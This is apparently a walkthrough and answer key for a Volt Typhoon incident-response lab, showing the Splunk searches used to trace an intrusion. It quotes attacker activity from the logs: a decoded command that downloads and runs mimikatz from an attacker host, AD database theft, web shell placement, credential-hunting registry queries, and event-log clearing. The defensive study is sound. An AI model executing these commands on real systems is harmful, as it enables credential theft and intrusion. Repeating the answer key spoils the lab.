# L2 - 15.1. Volt Typhoon

### Task 1 - IR Scenario

**Scenario**: The SOC has detected suspicious activity indicative of an advanced persistent threat (APT) group known as Volt Typhoon, notorious for targeting high-value organizations. Assume the role of a security analyst and investigate the intrusion by retracing the attacker's steps.

You have been provided with various log types from a two-week time frame during which the suspected attack occurred. Your ability to research the suspected APT and understand how they maneuver through targeted networks will prove to be just as important as your Splunk skills.

### Task 2 - Initial Access

Volt Typhoon often gains initial access to target networks by exploiting vulnerabilities in enterprise software. In recent incidents, Volt Typhoon has been observed leveraging vulnerabilities in Zoho ManageEngine ADSelfService Plus, a popular self-service password management solution used by organizations.

**Answer the questions below**

> Comb through the ADSelfService Plus logs to begin retracing the attacker’s steps. At what time (ISO 8601 format) was Dean's password changed and their account taken over by the attacker?
> 

2024-03-24T11:10:22

Open Splunk and navigate to **Search & Reporting**. Search for `index=*` and expand the time range to **All Time**. In the **Fields** sidebar, select **username**, then click **dean-admin**. Next, open **More Fields** in the sidebar, add **action_name**, and filter by **Password Change**. Two password change logs will appear. Ignore the initial failed attempt at the top and capture the timestamp from the successful attempt listed at the bottom.

![image.png](L2%20-%2015%201%20Volt%20Typhoon/image.png)

> Shortly after Dean's account was compromised, the attacker created a new administrator account. What is the name of the new account that was created?
> 

 **voltyp-admin**

Search `action_name="Enrollment"` to locate initial system registrations. Among the four listed usernames, `voltyp-admin` is the only account with a timestamp following Dean’s password change, making it the primary indicator of attacker access. The name `voltyp-admin` also strongly suggests administrative-level permissions.

![image.png](L2%20-%2015%201%20Volt%20Typhoon/image%201.png)

### Task 3 - Execution

Volt Typhoon is known to exploit Windows Management Instrumentation Command-line (WMIC) for a range of execution techniques. They leverage WMIC for tasks such as gathering information and dumping valuable databases, allowing them to infiltrate and exploit target networks. By using "living off the land" binaries (LOLBins), they blend in with legitimate system activity, making detection more challenging.

**Answer the questions below**

> In an information gathering attempt, what command does the attacker run to find information about local drives on server01 & server02?
> 

wmic /node:server01, server02 logicaldisk get caption, filesystem, freespace, size, volumename

Querying `WMIC` alongside `server02` confirms the attacker executed WMIC commands to enumerate local drive configurations on `server01` and `server02`.

![image.png](L2%20-%2015%201%20Volt%20Typhoon/image%202.png)

> The attacker uses ntdsutil to create a copy of the AD database. After moving the file to a web server, the attacker compresses the database. What password does the attacker set on the archive?
> 

 d5ag0nm@5t3r

Searching for ntdsutil ( `index = * *ntdsutil*` ) returned just one event without any useful details about archive files. Switching to a regex search for compressed extensions (`index=* | where match(command,"\\.(zip|rar|7z|tar|gz)")`) produced two events that contained the target archive password.

![image.png](L2%20-%2015%201%20Volt%20Typhoon/image%203.png)

![image.png](L2%20-%2015%201%20Volt%20Typhoon/image%204.png)

### Task 4 - Persistence

Our target APT frequently employs web shells as a persistence mechanism to maintain a foothold. They disguise these web shells as legitimate files, enabling remote control over the server and allowing them to execute commands undetected.

**Answer the questions below**

> To establish persistence on the compromised server, the attacker created a web shell using base64 encoded text. In which directory was the web shell placed?
> 

 C:\Windows\Temp\ 

Since ASPX files are commonly used to deploy web shells on IIS servers, I executed `index=* aspx` to filter for relevant file activity.

![image.png](L2%20-%2015%201%20Volt%20Typhoon/image%205.png)

### Task 5 - Defense Evasion

Volt Typhoon utilizes advanced defense evasion techniques to significantly reduce the risk of detection. These methods encompass regular file purging, eliminating logs, and conducting thorough reconnaissance of their operational environment.

**Answer the questions below**

> In an attempt to begin covering their tracks, the attackers remove evidence of the compromise. They first start by wiping RDP records. What PowerShell cmdlet does the attacker use to remove the “Most Recently Used” record?
> 

 Remove-ItemProperty

I executed `index=* remove` to scan all indexed logs for instances containing the term `remove`, targeting potential artifact deletion or account removal events.

![image.png](L2%20-%2015%201%20Volt%20Typhoon/image%206.png)

> The APT continues to cover their tracks by renaming and changing the extension of the previously created archive. What is the file name (with extension) created by the attackers?
> 

 cl64.gif

Building on the previous discovery that the target file was a `.7z` archive, I executed `index=* 7z` to successfully locate the newly generated file.

![image.png](L2%20-%2015%201%20Volt%20Typhoon/image%207.png)

> Under what regedit path does the attacker check for evidence of a virtualized environment?
> 

HKEY_LOCAL_MACHINE\SYSTEM\CurrentControlSet\Control

I aggregated command-line events using `index=* | stats count by CommandLine` to review executed commands, successfully extracting the targeted registry path.

![image.png](L2%20-%2015%201%20Volt%20Typhoon/image%208.png)

### Task 6 - Credential Access

Volt Typhoon often combs through target networks to uncover and extract credentials from a range of programs. Additionally, they are known to access hashed credentials directly from system memory.

**Answer the questions below**

> Using reg query, Volt Typhoon hunts for opportunities to find useful credentials. What three pieces of software do they investigate?
> 

 OpenSSH, putty, realvnc

Searching for `index=* "reg query"` allowed me to audit registry enumeration commands, where I identified three software installations under the `Software` key.

![image.png](L2%20-%2015%201%20Volt%20Typhoon/image%209.png)

> What is the full decoded command the attacker uses to download and run mimikatz?
> 

Invoke-WebRequest -Uri "http://voltyp.com/3/tlz/mimikatz.exe" -OutFile "C:\Temp\db2\mimikatz.exe"; Start-Process -FilePath "C:\Temp\db2\mimikatz.exe" -ArgumentList @("sekurlsa::minidump lsass.dmp", "exit") -NoNewWindow -Wait

I executed `index=* "exec" "="` to search for PowerShell execution commands containing Base64 padding (`=`). This query returned the event containing the Base64-encoded string.

![image.png](L2%20-%2015%201%20Volt%20Typhoon/image%2010.png)

![image.png](L2%20-%2015%201%20Volt%20Typhoon/image%2011.png)

### Task 7 - Discovery & Lateral Movement

**Discovery:** Volt Typhoon uses enumeration techniques to gather additional information about network architecture, logging mechanisms, successful logins, and software configurations, enhancing their understanding of the target environment for strategic purposes.

**Lateral Movement:** The APT has been observed moving previously created web shells to different servers as part of their lateral movement strategy. This technique facilitates their ability to traverse through networks and maintain access across multiple systems.

**Answer the questions below**

> The attacker uses wevtutil, a log retrieval tool, to enumerate Windows logs. What event IDs does the attacker search for?
> 

 4624 4625 4769

I executed `index=* "wevtutil"` to locate event log tampering activities. The search returned 12 events, from which I extracted the targeted Event IDs by inspecting the `CommandLine` field.

![image.png](L2%20-%2015%201%20Volt%20Typhoon/image%2012.png)

> Moving laterally to server-02, the attacker copies over the original web shell. What is the name of the new web shell that was created?
> 

AuditReport.jspx

Building on the identification of the `iisstart.aspx` web shell in Task 4, I ran `index=* "server-02" "iisstart.aspx"` to filter for activity specific to `server-02`.

![image.png](L2%20-%2015%201%20Volt%20Typhoon/image%2013.png)

### Task 8 - Collection

During the collection phase, Volt Typhoon extracts various types of data, such as local web browser information and valuable assets discovered within the target environment.

**Answer the questions below**

> The attacker is able to locate some valuable financial information during the collection phase. What three files does Volt Typhoon make copies of using PowerShell?
> 

 2022.csv 2023.csv 2024.csv

Based on the prompt's reference to file copying, I executed `index=* ("Copy-Item" OR "copy ")` to filter for relevant file duplication activity across command-line and PowerShell logs.

![image.png](L2%20-%2015%201%20Volt%20Typhoon/image%2014.png)

### Task 9 - C2 & Cleanup

**C2:** Volt Typhoon utilizes publicly available tools as well as compromised devices to establish discreet command and control (C2) channels.

**Cleanup:** To cover their tracks, the APT has been observed deleting event logs and selectively removing other traces and artifacts of their malicious activities.

**Answer the questions below**

> The attacker uses netsh to create a proxy for C2 communications. What connect address and port does the attacker use when setting up the proxy?
> 

 10.2.30.1 8443

I executed `index=* "netsh"` to audit `netsh` command executions and identify network-related setting changes.

![image.png](L2%20-%2015%201%20Volt%20Typhoon/image%2015.png)

> To conceal their activities, what are the four types of event logs the attacker clears on the compromised system?
> 

 Application Security Setup System

To isolate log-clearing activity, I executed `index=* "wevtutil cl"` to search PowerShell logs for `wevtutil` commands utilizing the `cl` (clear log) parameter.

![image.png](L2%20-%2015%201%20Volt%20Typhoon/image%2016.png)